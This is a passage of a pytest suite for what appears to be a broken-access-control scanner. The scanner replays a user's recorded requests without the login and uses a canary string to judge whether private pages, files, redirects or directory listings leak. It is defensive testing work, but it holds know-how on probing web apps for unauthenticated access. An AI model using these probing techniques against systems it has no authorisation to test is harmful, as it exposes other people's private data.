    # Once with the login and once without, although it was recorded twice.
    assert [bool(h.get("cookie")) for h in web.headers_for("/settings")] == [True, False]


def test_a_page_that_was_refused_before_login_is_not_public(web):
    web.pages["/me"] = "me"
    report = check(web, [get("/me", COOKIE)], before=[get("/me", status=401, started=1)])
    assert verdicts(report) == {"/me": Verdict.REVIEW}


def test_an_app_that_says_200_for_everything_is_not_a_false_alarm(web):
    count = iter(range(100, 200))

    def shell(request):
        if "session=s1" in request.headers.get("Cookie", ""):
            return "my page"
        return f'<input name="csrf" value="t{next(count)}"><p>log in to see {request.path}</p>'

    web.default = shell
    report = check(web, [get("/dashboard", COOKIE), get("/files/a.txt", COOKIE)])
    assert set(verdicts(report).values()) == {Verdict.PROTECTED}


def test_an_error_page_that_repeats_the_canary_is_not_a_leak(web):
    def missing(request):
        if "session=s1" in request.headers.get("Cookie", ""):
            return CANARY
        return 404, {}, f"Cannot GET {request.path}"

    web.default = missing
    report = check(web, [get(f"/files/{CANARY}.txt", COOKIE)])
    assert verdicts(report) == {f"/files/{CANARY}.txt": Verdict.PROTECTED}


# --- A page that needs more than a login -------------------------------------

PART = "/tags?_part=abc"
FRAME = 200, {"Content-Type": "text/x-component"}, "0: the frame of a page, without any data"
HERE = ("Next-Url", "/dashboard")  # where the browser was when it asked for a part of a page


def needs(name, page, otherwise=(307, {"Location": "/tags?_part=other"}, "")):
    """A part of a page that the app only gives with this header, with or without a login."""

    def app(request):
        found = page if request.headers.get(name) else otherwise
        return found(request) if callable(found) else found

    return app


def parts_of(web, page, *headers, path=PART):
    web.pages |= {"/dashboard": "<script src=app.js>", path: page}
    before = [get("/", ("Next-Url", "/signin"), started=1.0)]
    return check(web, [get("/dashboard", COOKIE), get(path, COOKIE, *headers)], before)


@pytest.mark.parametrize("here", ["/dashboard", "http://localhost:3000/dashboard"])
def test_a_part_of_a_page_that_everyone_gets_is_not_called_protected(web, here):
    report = parts_of(web, needs("Next-Url", FRAME), ("Next-Url", here))
    assert verdicts(report)[PART] == Verdict.SKIPPED
    assert [r.reason for r in report.results if r.path == PART] == [ONLY_A_PART]
    assert PART not in [page.path for page in [*report.private, *report.protected]]


def test_an_open_part_of_a_page_with_our_text_is_a_leak(web):
    report = parts_of(web, needs("Next-Url", f"0: my notes {CANARY}"), HERE)
    [found] = [r for r in report.results if r.path == PART]
    assert found.verdict == Verdict.CONFIRMED
    # Without this header, nobody can see it again.
    assert "Next-Url: /dashboard" in found.reason


def test_the_header_in_a_reason_is_what_we_sent(web):
    here = "/my%20notes?tag=a%26b"
    web.pages[here] = "x"
    web.pages[PART] = needs("Next-Url", f"0: my notes {CANARY}")
    report = check(web, [get(here, COOKIE), get(PART, COOKIE, ("Next-Url", here))])
    [found] = [r for r in report.results if r.path == PART]
    assert found.reason.endswith(f"Next-Url: {here}")
    assert found.needs == (("Next-Url", here),)


def test_a_page_that_is_just_open_needs_no_header(web):
    report = parts_of(web, f"0: my notes {CANARY}", HERE)
    [found] = [r for r in report.results if r.path == PART]
    assert (found.verdict, found.needs) == (Verdict.CONFIRMED, ())


def test_a_part_of_a_page_that_needs_the_login_is_protected(web):
    report = parts_of(web, needs("Next-Url", private("0: my notes")), HERE)
    assert verdicts(report)[PART] == Verdict.PROTECTED
    # The other checks have to send this header too, or they only test if it is there.
    assert HERE in next(page for page in report.protected if page.path == PART).headers


def test_an_open_answer_that_does_not_need_the_header_stays_a_review(web):
    report = parts_of(web, "all settings", HERE)
    assert verdicts(report)[PART] == Verdict.REVIEW


@pytest.mark.parametrize(
    "header",
    [
        ("X-Access", "0123456789abcdef"),
        ("X-Access", "/unknown/0123456789abcdef"),
        ("X-Access", "/dashboard?token=0123456789abcdef"),
        ("X-Access", "/s/s3ss10n-0f-al1ce"),
        ("X-Auth-Token", "/dashboard"),
        ("X-Access", "https://example.com/dashboard"),
    ],
)
def test_a_header_that_can_be_a_login_is_never_sent_without_one(web, header):
    secret = "/s/s3ss10n-0f-al1ce"
    web.pages |= {"/dashboard": "x", secret: "x"}
    web.pages[PART] = needs(header[0], "0: mine", (401, {}, ""))
    session = "Cookie", "session=s3ss10n-0f-al1ce"
    pages = [get(path, session) for path in ("/dashboard", "/dashboard?token=1", secret)]
    report = check(web, [*pages, get(PART, session, header)])
    assert verdicts(report)[PART] == Verdict.PROTECTED
    without = [headers for _, headers in web.seen if "cookie" not in headers]
    assert without and not [h for h in without if header[0].lower() in h]


def test_a_redirect_to_the_same_page_says_nothing_if_we_left_out_a_header(web):
    tree = "X-Tree", "[dashboard,[tags]]"  # we don't know what this is, so we never send it
    report = parts_of(web, needs("X-Tree", FRAME), tree)
    assert verdicts(report)[PART] == Verdict.SKIPPED
    # With a login that is not in a cookie, this is just what a visitor gets.
    report = parts_of(web, needs("X-Auth-Token", FRAME), ("X-Auth-Token", "0123456789abcdef"))
    assert verdicts(report)[PART] == Verdict.PROTECTED


def test_a_redirect_to_the_same_page_is_protected_if_only_the_login_is_missing(web):
    page = needs("Cookie", "mine", (302, {"Location": "?login=1"}, ""))
    assert verdicts(parts_of(web, page))[PART] == Verdict.PROTECTED
    # We left out another header too, but with only the login it works.
    assert verdicts(parts_of(web, page, ("X-Tree", "[b]")))[PART] == Verdict.PROTECTED


# --- An error page with the name of our project on it -------------------------

SETTINGS = f"/me/{CANARY}/settings"
SAYS_NO = [401, 403, 404, 410]


def project(answer, other=None):
    """Settings that only we can open. A stranger gets `answer`, and `other` for another name."""

    def app(request):
        if "Cookie" in request.headers:
            return f"settings of {CANARY}"
        real = f"/{CANARY}" in request.path or not other
        return answer if real else other

    return app


@pytest.mark.parametrize("status", SAYS_NO)
def test_an_error_page_with_the_name_from_the_address_is_not_a_leak(web, status):
    # The name is only there if the project exists, so a made-up name gets another page.
    named = status, {}, f"<h1>me / {CANARY}</h1><p>No such page</p>"
    web.default = project(named, other=(status, {}, "<p>No such page</p>"))
    assert verdicts(check(web, [get(SETTINGS, COOKIE)])) == {SETTINGS: Verdict.PROTECTED}


@pytest.mark.parametrize("status", SAYS_NO)
@pytest.mark.parametrize(
    ("path", "headers", "body"),
    [
        ("/me/7/settings", {}, f"<h1>me / {CANARY}</h1><p>No such page</p>"),
        (SETTINGS, {}, f"settings of {CANARY}"),
        (SETTINGS, {"Content-Disposition": "attachment"}, f"all my notes: {CANARY}"),
    ],
    ids=["not in the address", "the page itself", "a download"],
)
def test_our_text_on_an_error_page_can_still_be_a_leak(web, path, headers, body, status):
    web.pages[path] = project((status, headers, body))
    assert verdicts(check(web, [get(path, COOKIE)])) == {path: Verdict.CONFIRMED}


def test_a_broken_page_with_our_text_is_still_a_leak(web):
    web.pages[SETTINGS] = project((500, {}, f"error while reading {CANARY}"))
    assert verdicts(check(web, [get(SETTINGS, COOKIE)])) == {SETTINGS: Verdict.CONFIRMED}


def test_an_error_page_that_shows_our_text_for_every_name_is_a_leak(web):
    # Such as a list of the newest notes below "not found". Nobody repeated a name here.
    listed = project((404, {}, f"<p>No such page</p><li>{CANARY}</li>"))
    web.default = lambda r: listed(r) if r.path.startswith("/me/") else (404, {}, "")
    assert verdicts(check(web, [get(SETTINGS, COOKIE)])) == {SETTINGS: Verdict.CONFIRMED}


# --- A file that is open under every name ------------------------------------

EVERY_NAME = f"/files/12/{CANARY}.txt"


def every_name(file, other=(404, {}, "no such page")):
    """An app that finds a file by its number, and never looks at the name behind it."""
    return lambda request: file if request.path.startswith("/files/12/") else other


@pytest.mark.parametrize(
    "file",
    [
        (200, {"Content-Type": "text/plain"}, f"my private notes {CANARY}"),
        (200, {"Content-Type": "image/png"}, b"\x89PNG\0" + CANARY.encode()),
        (200, {"Content-Disposition": f'attachment; filename="{CANARY}.txt"'}, "my notes"),
    ],
    ids=["text", "picture", "name of the download"],
)
def test_a_file_that_is_open_under_every_name_is_a_leak(web, file):
    # We never sent our real name in the other requests, so the app didn't just repeat it.
    web.default = every_name(file)
    assert verdicts(check(web, [get(EVERY_NAME, COOKIE)])) == {EVERY_NAME: Verdict.CONFIRMED}


def test_a_file_that_is_only_open_with_a_login_is_protected_under_every_name(web):
    web.default = private(f"my private notes {CANARY}")
    assert verdicts(check(web, [get(EVERY_NAME, COOKIE)])) == {EVERY_NAME: Verdict.PROTECTED}


def site(text, status=200):
    """A page of a site that got our test text as its name during the setup."""
    return status, {"Content-Type": "text/html"}, f"<title>{CANARY}</title><p>{text}</p>"


HTML = {"response_headers": [("Content-Type", "text/html")], "started": 1.0}


@pytest.mark.parametrize("login_page", ["/", "/login"])
@pytest.mark.parametrize(
    "stranger",
    [site("Log in"), site("Page not found", 404), site("Not in this folder", 404)],
    ids=["login page", "missing page", "another missing page"],
)
def test_our_text_as_the_name_of_the_site_is_not_a_leak(web, stranger, login_page):
    inside = private(f"my notes {CANARY}")

    def app(request):
        if "Cookie" in request.headers:
            return inside(request)
        in_folder = request.path.startswith("/files/")
        return stranger if in_folder else site("Page not found", 404)

    web.pages[login_page] = site("Log in")
    web.default = app
    report = check(web, [get(EVERY_NAME, COOKIE)], before=[get(login_page, **HTML)])
    assert verdicts(report) == {EVERY_NAME: Verdict.PROTECTED}


def test_an_app_that_shows_the_name_of_the_site_everywhere_is_not_a_leak(web):
    web.default = site("Loading...")
    report = check(web, [get(EVERY_NAME, COOKIE)], before=[get("/", **HTML)])
    assert verdicts(report) == {EVERY_NAME: Verdict.PROTECTED}


def test_a_start_page_that_lists_our_notes_does_not_hide_an_open_file(web):
    # That page is a leak too, so our text on it is not just the name of the site.
    web.pages = {"/": site("New: my notes"), "/login": "<p>Log in</p>"}
    web.default = every_name((200, {}, f"my private notes {CANARY}"))
    before = [get(path, **HTML) for path in web.pages]
    report = check(web, [get(EVERY_NAME, COOKIE)], before=before)
    assert verdicts(report) == {EVERY_NAME: Verdict.CONFIRMED}


def test_an_open_file_is_never_called_protected_if_our_text_is_everywhere(web):
    # Here our text proves nothing, but a visitor still gets the same file as someone with a login.
    file = 200, {"Content-Type": "text/plain"}, f"my private notes {CANARY}"
    web.default = every_name(file, other=site("Page not found", 404))
    web.pages["/"] = site("Log in")
    report = check(web, [get(EVERY_NAME, COOKIE)], before=[get("/", **HTML)])
    assert verdicts(report) == {EVERY_NAME: Verdict.REVIEW}


@pytest.mark.parametrize(
    "path", ["/logout", "/user/log-out?x=1", "/?action=sign_out", "/api/Logoff", "/signout.php"]
)
def test_logout_links_are_never_requested(web, path):
    assert is_logout(path)
    report = check(web, [get(path, COOKIE)])
    assert web.seen == []
    assert report.skipped == {"would end your session": 1}


@pytest.mark.parametrize("path", ["/blog/outside", "/catalog?out=1", "/signature", "/layout"])
def test_normal_links_are_not_logout_links(path):
    assert not is_logout(path)


def test_requests_that_can_not_be_repeated_are_counted(web):
    post = Exchange(started=11, method="POST", path="/a", status=200)
    report = check(web, [post, post, get("/ws", status=101)])
    assert web.seen == []
    assert sum(report.skipped.values()) == 3


def test_a_token_in_the_address_is_neither_sent_nor_shown(web):
    web.pages = {"/a?token=abc": "mine", "/a": "public after all"}
    report = check(web, [get("/a?token=abc", COOKIE)])
    assert "/a" in [path for path, _ in web.seen]
    assert "abc" not in str(report)


def test_a_session_that_ends_during_the_check_is_noticed(web):
    left = [1]  # the session works for one request

    def page(request):
        if "session=s1" in request.headers.get("Cookie", "") and left:
            left.pop()
            return "mine"
        return 401, {}, ""

    web.pages["/private"] = page
    assert check(web, [get("/private", COOKIE)]).session_ended
    web.pages["/private"] = private("mine")
    assert not check(web, [get("/private", COOKIE)]).session_ended


# --- A login page with the time on it ---------------------------------------


def clock(web, more=""):
    """Every page has the time on it. That stays the same for our first requests to the login."""

    def everywhere(request):
        if "session=s1" in request.headers.get("Cookie", ""):
            return f"<p>my page {request.path}</p>"
        now = "12:31:07" if len(web.seen) > 10 else "12:30:01"
        text = more if request.path == "/leak" else ""
        return f"<form>Log in <input name=password></form>{text}<p>made at {now}</p>"

    web.default = everywhere
    return check(
        web,
        [get(path, COOKIE) for path in ("/one", "/two", "/three", "/leak", "/four")],
        [get("/login", started=1.0, response_headers=[("Content-Type", "text/html")])],
    )


def test_a_login_page_with_another_time_on_it_is_still_the_login_page(web):
    assert set(verdicts(clock(web)).values()) == {Verdict.PROTECTED}
    # One more request is enough: after that, we know which part is the time.
    assert len(web.headers_for("/login")) == 3


@pytest.mark.parametrize("more", ["<p>mail for bob</p>", " bob ", f"<li>{CANARY}</li>"])
def test_something_else_on_the_login_page_is_not_the_time(web, more):
    wanted = Verdict.CONFIRMED if CANARY in more else Verdict.REVIEW
    result = verdicts(clock(web, more))
    assert result.pop("/leak") == wanted
    assert set(result.values()) == {Verdict.PROTECTED}


def test_one_other_word_on_the_login_page_is_not_the_time(web):
    login = [get("/login", started=1.0, response_headers=[("Content-Type", "text/html")])]
    web.pages["/login"] = "<p>Log in as guest</p>"
    web.pages["/me"] = lambda r: "mine" if "Cookie" in r.headers else "<p>Log in as bob</p>"
    assert verdicts(check(web, [get("/me", COOKIE)], login)) == {"/me": Verdict.REVIEW}


# --- A page behind a redirect -----------------------------------------------

FILE = f"/files/{CANARY}.txt"


def moved(to, stranger=None):
    """A page that sends everyone on, and a visitor to another place if there is a `stranger`."""

    def page(request):
        with_login = "session=s1" in request.headers.get("Cookie", "")
        return 302, {"Location": to if with_login or stranger is None else stranger}, ""

    return page


@pytest.mark.parametrize("path", ["/attachments/1", FILE])
@pytest.mark.parametrize("signed", ["/blob/1?signature=a1", f"/blob/{CANARY}.txt?signature=a1"])
def test_a_private_file_behind_a_redirect_is_a_leak(web, path, signed):
    web.pages = {path: moved("/step"), "/step": moved(f"..{signed}"), signed: f"mine {CANARY}"}
    report = check(web, [get(path, COOKIE)])
    assert verdicts(report) == {path: Verdict.CONFIRMED}
    # Nothing of the session goes along.
    [_, alone] = web.headers_for(path)
    assert "cookie" not in alone
    assert not any("cookie" in headers for headers in web.headers_for(signed))
    # Someone who opens this address with `curl` has to follow it too.
    assert report.results[0].redirected
    assert report.results[0].reason == f"after a redirect, the answer contains {CANARY}"


def test_a_redirect_on_the_own_address_of_the_app_is_followed_too(web):
    web.pages = {"/a/1": moved("http://localhost:3000/blob/1"), "/blob/1": CANARY}
    host = ("Host", "localhost:3000")
    assert verdicts(check(web, [get("/a/1", COOKIE, host)])) == {"/a/1": Verdict.CONFIRMED}
    assert web.headers_for("/blob/1")[0]["host"] == "localhost:3000"
    part = "http://localhost:8000/a/1"
    assert verdicts(check(web, [get(part, COOKIE)])) == {part: Verdict.PROTECTED}


@pytest.mark.parametrize(
    "to",
    [
        "/logout?next=/blob/1",
        "/account/sign-out",
        "/go?to=%2Flogout",
        "http://localhost:9000/blob/1",  # another part of the app
        "https://cloud.example.com/blob/1",
        "//cloud.example.com/blob/1",
        "http://[/blob/1",
        "/blob/1?s=s3ss10n-0f-al1ce",  # something of the session
        "/blob/1/s3ss10n%2D0f-al1ce",
    ],
)
def test_some_redirects_are_never_followed(web, to):
    web.default = f"mine {CANARY}"
    web.pages = {"/attachments/1": moved(to)}
    cookie = ("Cookie", "session=s1; key=s3ss10n-0f-al1ce")
    report = check(web, [get("/attachments/1", cookie)])
    assert verdicts(report) == {"/attachments/1": Verdict.PROTECTED}
    assert not [path for path, _ in web.seen if "blob" in path or "out" in path]


def test_a_redirect_to_a_login_page_is_protected(web):
    def everywhere(request):
        if request.path.startswith("/files/"):
            return moved("/blob/1", f"/sign-in?next={request.path}")(request)
        return f"<p>Log in to see {request.path}</p>"  # it also repeats the name of the file

    web.default = everywhere
    web.pages = {"/notes/1": moved("/notes/1/read", "/login?next=1")}
    before = [get("/login", started=1.0)]
    report = check(web, [get("/notes/1", COOKIE), get(FILE, COOKIE)], before)
    assert set(verdicts(report).values()) == {Verdict.PROTECTED}
    # What visitors opened before the login is a page for visitors, so there is nothing to see.
    assert not web.headers_for("/login?next=1")


def log_in_first(request):
    """A login page that says where you go after it. Its own address only has that in code."""
    wanted = base64.urlsafe_b64decode(request.path.partition("=")[2]).decode()
    return f"<p>Log in to open {wanted}</p>"


def ask_for_a_login(request):
    code = base64.urlsafe_b64encode(request.path.encode()).decode()
    return 302, {"Location": f"/sso?state={code}"}, ""


def test_a_login_page_that_says_where_you_go_next_is_not_a_leak(web):
    def everywhere(request):
        if request.path.startswith("/sso"):
            return log_in_first(request)
        with_login = "session=s1" in request.headers.get("Cookie", "")
        return moved("/blob/1")(request) if with_login else ask_for_a_login(request)

    web.default = everywhere
    # Only someone with a login goes to the file. A visitor is sent to another place.
    assert verdicts(check(web, [get(FILE, COOKIE)])) == {FILE: Verdict.PROTECTED}
    assert not [path for path, _ in web.seen if path.startswith("/sso")]


def test_a_login_page_after_a_second_redirect_is_not_a_leak(web):
    # Many apps first add the `/` at the end, and only then ask for a login.
    note = f"/notes/{CANARY}"

    def everywhere(request):
        if request.path.startswith("/sso"):
            return log_in_first(request)
        if not request.path.endswith("/"):
            return moved(request.path + "/")(request)
        with_login = "session=s1" in request.headers.get("Cookie", "")
        return "my note" if with_login else ask_for_a_login(request)

    web.default = everywhere
    pages = [replace(get(note, COOKIE), status=302), get(note + "/", COOKIE)]
    report = check(web, pages)
    assert verdicts(report) == dict.fromkeys([note, note + "/"], Verdict.PROTECTED)


def test_a_page_that_only_sends_us_on_with_a_login_is_not_followed(web):
    # Such as a login page. A visitor gets no redirect there, so there is nothing to follow.
    with_login = moved("/")
    page = lambda r: with_login(r) if "Cookie" in r.headers else f"log in {CANARY}"  # noqa: E731
    web.pages = {f"/login?for={CANARY}": page}
    web.default = lambda r: f"log in {r.path.partition('=')[2]}"
    check(web, [get(f"/login?for={CANARY}", COOKIE)])
    made_up = [path for path, _ in web.seen if path.startswith("/login?for=unlatched-")]
    assert len(made_up) == 4  # with a login, without one, and two made-up names


def looks_for_the_note_first(web, place, body):
    """Only for a note that exists, a visitor is sent to the login."""
    web.default = 404, {}, "no such note"
    web.pages["/login"] = "log in"
    mine = private(f"mine {CANARY}")
    visitor = 302, {"Location": place.replace("http://app", web.url)}, body
    web.pages[NOTE] = lambda r: mine(r) if "Cookie" in r.headers else visitor
    before = [get("/", started=1.0), get("/login", started=1.0)]
    return verdicts(check(web, [get(NOTE, COOKIE)], before))[NOTE]


NOTE = f"/notes/{CANARY}"
NEXT = f"/login?a=1&next={NOTE}"


@pytest.mark.parametrize(
    ("place", "body"),
    [
        (NEXT, ""),
        (NEXT, f"Found. Redirecting to {NEXT}"),
        (NEXT, f'<a href="{html.escape(NEXT)}">Found</a>.'),
        (f"http://app{NEXT}", f'<a href="{html.escape(NEXT)}">log in</a>'),
        (f"/login?next={quote(NOTE, safe='')}", f"<p>You wanted {NOTE}</p>"),
        (f"/login?a=1&note={CANARY}", f'<a href="/login?a=1&amp;note={CANARY}">Found</a>.'),
        ("/login", f'<a href="/login?next={quote(NOTE, safe="")}">log in</a>'),
        ("/", f"<p>You wanted {NOTE}</p>"),
    ],
)
def test_a_redirect_that_only_repeats_the_address_is_not_a_leak(web, place, body):
    assert looks_for_the_note_first(web, place, body) == Verdict.PROTECTED


@pytest.mark.parametrize("name", [f"/{CANARY}.txt", f"?file={CANARY}.txt"])
def test_an_open_link_with_a_new_code_every_time_is_a_leak(web, name):
    # We don't follow it, but it is no page for visitors, and the app has no such link for others.
    web.pages[FILE] = lambda r: (302, {"Location": f"/dl/{secrets.token_hex(8)}{name}"}, "")
    web.default = lambda r: f"mine {CANARY}" if r.path.startswith("/dl/") else (404, {}, "")
    assert verdicts(check(web, [get(FILE, COOKIE)])) == {FILE: Verdict.CONFIRMED}


@pytest.mark.parametrize(
    ("path", "status"),
    [("/notes/1", 302), (NOTE, 201)],  # another address, and a page that is no redirect
)
def test_our_text_next_to_a_login_page_can_still_be_a_leak(web, path, status):
    web.pages |= {path: (status, {"Location": NEXT}, ""), "/login": "log in"}
    web.default = 404, {}, "no such note"
    report = check(web, [get(path, COOKIE)], [get("/login", started=1.0)])
    assert verdicts(report)[path] == Verdict.CONFIRMED


@pytest.mark.parametrize("place", ["/login", NEXT])
@pytest.mark.parametrize("body", [f"<li>{CANARY}</li>", f"<a href={NOTE}>{CANARY}</a>"])
def test_a_private_page_that_comes_with_the_redirect_is_a_leak(web, place, body):
    # Such as in PHP, if the app forgets to stop after `header("Location: ...")`.
    assert looks_for_the_note_first(web, place, body) == Verdict.CONFIRMED


LOST = (502, {"Server": "mitmproxy 1.0"}, "server closed connection")  # the proxy got no answer


def past_the_same_login(answer):
    """With or without a login, a file is first sent to `/sso`. Only there, a visitor has to stop.

    `answer` is what a visitor gets there. It gets the address of the file.
    """

    def everywhere(request):
        if not request.path.startswith("/sso"):
            return ask_for_a_login(request)
        if "session=s1" in request.headers.get("Cookie", ""):
            return f"mine {CANARY}"
        return answer(base64.urlsafe_b64decode(request.path.partition("=")[2]).decode())

    return everywhere


def test_a_login_page_that_everyone_passes_is_not_a_leak(web):
    # Its own address only has the name of our file in code, but the page can read that.
    web.default = past_the_same_login(lambda wanted: f"<p>Log in to open {wanted}</p>")
    assert verdicts(check(web, [get(FILE, COOKIE)])) == {FILE: Verdict.PROTECTED}


@pytest.mark.parametrize(
    "made_up",
    [
        (404, {}, "no such file"),
        moved("/sign-in"),
        "<p>There is no such file</p>",
        None,  # every name leads to the same list, and our file is in it
    ],
)
def test_a_leak_behind_a_redirect_with_our_name_stays_confirmed(web, made_up):
    times = iter(range(10, 60))

    def answer(wanted):
        if CANARY in wanted or made_up is None:
            return f"<li>{CANARY}</li><p>12:30:{next(times)}</p>"
        return made_up(SimpleNamespace(headers={})) if callable(made_up) else made_up

    web.default = past_the_same_login(answer)
    web.pages["/sign-in"] = "log in"
    report = check(web, [get(FILE, COOKIE)])
    assert verdicts(report) == {FILE: Verdict.CONFIRMED}
    assert report.results[0].redirected


@pytest.mark.parametrize("lost", [LOST, (429, {}, "")])
def test_a_lost_answer_for_a_made_up_name_behind_a_redirect_is_not_a_verdict(web, lost):
    web.default = past_the_same_login(lambda wanted: f"mine {wanted}" if CANARY in wanted else lost)
    assert verdicts(check(web, [get(FILE, COOKIE)])) == {FILE: Verdict.SKIPPED}


@pytest.mark.parametrize("answer", [(503, {}, "busy"), (429, {}, ""), LOST])
def test_an_error_behind_a_redirect_does_not_make_it_protected(web, answer):
    web.pages = {"/a/1": moved("/blob/1"), "/blob/1": answer}
    assert verdicts(check(web, [get("/a/1", COOKIE)])) == {"/a/1": Verdict.SKIPPED}
    web.pages["/blob/1"] = (403, {}, "no")
    assert verdicts(check(web, [get("/a/1", COOKIE)])) == {"/a/1": Verdict.PROTECTED}


def test_a_redirect_that_never_ends_is_protected(web):
    web.pages = {"/a": moved("/b"), "/b": moved("/a")}
    assert verdicts(check(web, [get("/a", COOKIE)])) == {"/a": Verdict.PROTECTED}
    assert len(web.seen) < 12


def test_a_page_behind_a_redirect_that_we_can_not_judge_is_not_called_protected(web):
    # The made-up names get no answer, so our text can be just the address again.
    where = f"/blob/{CANARY}.txt"
    web.default = lambda r: (404, {}, "") if CANARY in r.path else (429, {}, "")
    web.pages = {"/a/1": moved("/step"), "/step": moved(where), where: f"mine {CANARY}"}
    assert verdicts(check(web, [get("/a/1", COOKIE)])) == {"/a/1": Verdict.SKIPPED}


def sent_to(place, path=FILE, **fields):
    """A recorded page that sent the browser on."""
    location = [("Location", place)]
    return replace(get(path, COOKIE, **fields), status=302, response_headers=location)


def in_code(path, page="/sso?state="):
    return page + base64.urlsafe_b64encode(path.encode()).decode()


@pytest.mark.parametrize("start", ["", "..", "http://127.0.0.1:{port}"])
@pytest.mark.parametrize("known", [(), ("/login", in_code("/"))])
def test_a_login_page_with_the_address_in_code_is_not_a_leak(web, start, known):
    # The browser came past it with a login, so we also ask for that page itself.
    web.default = past_the_same_login(lambda wanted: f"<p>Log in to open {wanted}</p>")
    place = start.format(port=web.url.rpartition(":")[2]) + in_code(FILE)
    before = [get(path, started=1.0) for path in known]
    report = check(web, [sent_to(place), get(in_code(FILE), COOKIE)], before)
    assert verdicts(report)[in_code(FILE)] == Verdict.REVIEW


@pytest.mark.parametrize("known", [(), ("/login", in_code("/"))])
def test_a_login_page_after_two_redirects_is_not_a_leak(web, known):
    second = in_code(FILE, "/login?next=")
    pages = past_the_same_login(lambda wanted: f"<p>Log in to open {wanted}</p>")

    def everywhere(request):
        if request.path.startswith("/files/"):
            return 302, {"Location": in_code(request.path, "/login?next=")}, ""
        if request.path.startswith("/login?next="):
            return 302, {"Location": request.path.replace("/login?next=", "/sso?state=")}, ""
        return pages(request)

    web.default = everywhere
    logged_in = [sent_to(second), sent_to(in_code(FILE), second), get(in_code(FILE), COOKIE)]
    report = check(web, logged_in, [get(path, started=1.0) for path in known])
    assert Verdict.CONFIRMED not in verdicts(report).values()
    assert verdicts(report)[in_code(FILE)] == Verdict.REVIEW


def test_a_link_in_code_that_works_for_everyone_stays_confirmed(web):
    link = in_code(FILE, "/blob?key=")
    web.pages = {FILE: moved(link), f"/show/{CANARY}": moved(link), link: f"mine {CANARY}"}
    logged_in = [sent_to(link), sent_to(link, f"/show/{CANARY}"), get(link, COOKIE)]
    report = check(web, logged_in)
    assert set(verdicts(report).values()) == {Verdict.CONFIRMED}
    # With only the login, someone gets the link. Then everyone who has it can still open it.
    web.pages |= {FILE: moved(link, "/login"), f"/show/{CANARY}": moved(link, "/login")}
    web.pages["/login"] = "log in"
    assert verdicts(check(web, logged_in))[link] == Verdict.CONFIRMED


def test_a_leak_behind_a_redirect_is_confirmed_if_a_made_up_name_breaks_the_app(web):
    web.pages = {FILE: (302, {"Location": "/blob/1"}, ""), "/blob/1": f"mine {CANARY}"}
    web.default = 500, {}, "error"
    assert verdicts(check(web, [get(FILE, COOKIE)])) == {FILE: Verdict.CONFIRMED}


def test_a_signed_link_that_works_with_every_name_is_a_leak(web):
    # Such as one that only uses the name for the download. Our real text is there for each name.
    web.pages[FILE] = 302, {"Location": f"/dl?sig=a1&name={CANARY}.txt"}, ""
    web.default = lambda r: f"mine {CANARY}" if "sig=a1" in r.path else (404, {}, "")
    assert verdicts(check(web, [get(FILE, COOKIE)])) == {FILE: Verdict.CONFIRMED}


def test_a_login_page_that_repeats_its_own_address_is_no_leak_behind_a_redirect(web):
    # The app looks for the file first, so only the last address can show that it is a repetition.
    def app(request):
        if not request.path.startswith("/sso"):
            return 404, {}, "no such file"
        return "inside" if "Cookie" in request.headers else f"log in for {request.path[10:]}"

    web.pages[FILE] = 302, {"Location": f"/sso?next={FILE}"}, ""
    web.default = app
    assert verdicts(check(web, [get(FILE, COOKIE)])) == {FILE: Verdict.PROTECTED}


@pytest.mark.parametrize("made_up", [(500, {}, "error"), (429, {}, ""), LOST])
def test_an_open_page_stays_confirmed_if_the_address_before_it_says_nothing(web, made_up):
    # We only saw that it is open, and not that it repeats an address.
    web.pages = {FILE: moved("/blob/1", "/login"), "/blob/1": f"mine {CANARY}", "/login": "log in"}
    web.default = made_up
    report = check(web, [sent_to("/blob/1"), get("/blob/1", COOKIE)])
    assert verdicts(report)["/blob/1"] == Verdict.CONFIRMED


def test_a_list_that_an_address_with_our_name_leads_to_stays_confirmed(web):
    web.pages["/notes"] = f"<li>{CANARY}</li>"
    web.default = moved("/notes")  # also for every other name
    logged_in = [sent_to("/notes", f"/add?name={CANARY}"), get("/notes", COOKIE)]
    assert verdicts(check(web, logged_in))["/notes"] == Verdict.CONFIRMED


def test_we_never_send_a_credential_or_log_out_to_compare_an_address(web):
    web.default = past_the_same_login(lambda wanted: f"<p>Log in to open {wanted}</p>")
    pages = [sent_to("/a", f"/files/{CANARY}?x=t0k3n-0f-al1ce")]
    pages += [sent_to("/b", f"/logout?next={CANARY}")]
    pages += [replace(sent_to("/c", f"/post/{CANARY}"), method="POST")]
    web.pages = dict.fromkeys(["/a", "/b", "/c"], f"mine {CANARY}")
    logged_in = [*pages, *(get(path, COOKIE) for path in web.pages)]
    check(web, logged_in, passwords={"t0k3n-0f-al1ce"})
    alone = [path for path, headers in web.seen if "cookie" not in headers]
    assert any(path.startswith("/files/unlatched-") for path in alone)
    assert not [path for path in alone if "t0k3n" in path or "logout" in path or "post" in path]


# --- An error in the middle -------------------------------------------------


@pytest.mark.parametrize(
    ("error", "reason"),
    [
        (NotOurNotes("not a normal file"), "notes of our own proxy or DNS server were changed"),
        (SandboxError("no such container"), "Docker gave an error"),
        (MemoryError(), "not enough memory"),
    ],
)
def test_an_error_keeps_the_results_and_says_why_it_stopped(error, reason):
    limit = TimeLimit()
    with limit.keep_results():
        raise error
    assert limit.error is error
    assert len(limit.not_complete) == 1
    assert reason in limit.stopped


# --- Check 2 ----------------------------------------------------------------


def listing(*names):
    links = "".join(f'<a href="{name}">{name}</a>' for name in names)
    return f"<title>Index of /</title>{links}"


def folders(web, *paths, canary_in=()):
    logged_in = [get(p, COOKIE, canary_received=p in canary_in) for p in paths]
    replayer = Replayer(web.url, SECRET, pause=0)
    results = check_listings(replayer, {BEFORE: [], ALICE: logged_in}, canary=CANARY)
    return {r.path: r.verdict for r in results.results}


def test_a_folder_that_shows_no_list_is_remembered_as_closed(web):
    web.pages["/media/"] = listing("a.png")
    files = [get("/media/x/a.png", COOKIE)]
    check = check_listings(
        Replayer(web.url, SECRET, pause=0), {BEFORE: [], ALICE: files}, canary=CANARY
    )
    assert check.closed == ["/media/x/"]


def test_a_listing_with_the_canary_file_is_confirmed(web):
    web.pages["/media/"] = listing("a", f"{CANARY}.txt")
    assert folders(web, "/media/x/a.png") == {"/media/": Verdict.CONFIRMED}


def test_a_listing_with_the_name_the_app_gave_our_file_is_confirmed(web):
    web.pages["/media/"] = listing("9f8e7d.txt")
    found = folders(web, "/media/9f8e7d.txt", canary_in=["/media/9f8e7d.txt"])
    assert found == {"/media/": Verdict.CONFIRMED}


def test_a_list_with_our_file_is_confirmed_in_every_format(web):
    file = f"/media/{CANARY}.txt"
